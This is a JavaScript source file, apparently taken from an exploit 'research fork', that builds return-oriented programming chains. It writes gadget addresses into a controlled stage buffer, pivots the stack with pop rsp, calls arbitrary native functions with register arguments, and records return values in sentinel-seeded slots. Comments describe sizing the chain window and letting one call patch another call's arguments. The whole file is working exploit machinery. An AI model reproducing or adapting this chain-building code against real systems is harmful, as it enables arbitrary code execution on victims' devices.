//#region Constants
const ROP_H = 0x4000;
// Research fork 2026-12-07 (v9): was ROP_H + 0x1800. The chain is consumed as a
// stack inside the stage, and between the old limit and STAGE_READ_TEST
// (0x8000) nothing else lives, so the window is 0x3000 bytes.
// v10 (2026-12-07 night): ROP_H + 0x3f00 — the same free space, up to 0x100
// bytes below STAGE_READ_TEST. A scenario page (eleven steps, each with its
// error-code tail and its report sends) is 0x3830 bytes (emulated).
const ROP_LIMIT = ROP_H + 0x3f00;
const PIVOT_BUF = 0x380;
const PIVOT_BUF_ARG = 0x388;
const CHAIN_SENTINEL_LO = 0xdeadbeef;
const CHAIN_SENTINEL_HI = 0xdeadbeef;
//#endregion

//#region Chain
function mount_pivot(stage, targets, c1, cursor) {
  if (ROP_H + cursor > ROP_LIMIT) throw new Error('ROP_TOO_LONG|' + cursor);

  stage_write64(stage_view, PIVOT_BUF, targets.pop_rsp);
  stage_write64(stage_view, PIVOT_BUF_ARG, stage.backing + ROP_H);
  stage_write64(stage_view, STAGE_K + 8, stage.backing + PIVOT_BUF);
  stage_write64(stage_view, STAGE_K + 16, targets.pivot_target);
}

// Per-call options (research fork 2026-12-07, v9):
//   no_rax: true      emit no `pop rax` pair: the call starts with the rax the
//                     call before left (a store gadget then writes that value)
//   result: <address> store rax there instead of the default result slot
//   quiet: true       boot.js does not beacon the (unused) default slot
// Every call needs an args array.
function rop_call_bytes(call, results) {
  const c = call || {};
  return (c.no_rax ? 0 : 16) + 6 * 16 + 8 + (results ? 24 : 0);
}

// The stage address of the qword that call `index` pops into its argument
// register `arg` (0 = rdi … 5 = r9). `calls` must be the array exactly as it
// is built, `results` the same switch. Used to let one call write another
// call's argument: a chain that fills in its own pointer.
function rop_arg_slot(stage, calls, index, arg, results) {
  let cursor = 0;
  for (let i = 0; i < index; i++) cursor += rop_call_bytes(calls[i], results);
  cursor += (calls[index] && calls[index].no_rax ? 0 : 16) + arg * 16 + 8;
  return stage.backing + ROP_H + cursor;
}

function build_call_sequence(stage, targets, calls, c1, results) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };
  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];

  for (let index = 0; index < calls.length; index++) {
    const call = calls[index];
    if (!call.no_rax) emit_pair(targets.pop_rax, to_bigint(call.rax === undefined ? 0 : call.rax));
    for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(call.args && call.args[i] !== undefined ? call.args[i] : 0));
    emit(to_bigint(call.address));
    if (results) {
      emit_pair(targets.pop_rdi, call.result === undefined ? stage.backing + results + index * 8 : to_bigint(call.result));
      emit(targets.store_rax);
    }
  }

  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}

function build_call_chain(stage, targets, address, args, c1, slot, rax, restore = 0) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  emit_pair(targets.pop_rax, to_bigint(rax ?? 0));

  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];
  for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(args[i] ?? 0));

  emit(to_bigint(address));
  emit_pair(targets.pop_rdi, stage.backing + slot);
  emit(targets.store_rax);
  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}
//#endregion

//#region Result slot
function seed_result(offset) {
  stage_write32(stage_view, offset, CHAIN_SENTINEL_LO);
  stage_write32(stage_view, offset + 4, CHAIN_SENTINEL_HI);
}

function result_is_seeded(offset) {
  return stage_view.getUint32(offset, true) === CHAIN_SENTINEL_LO && stage_view.getUint32(offset + 4, true) === CHAIN_SENTINEL_HI;
}
//#endregion
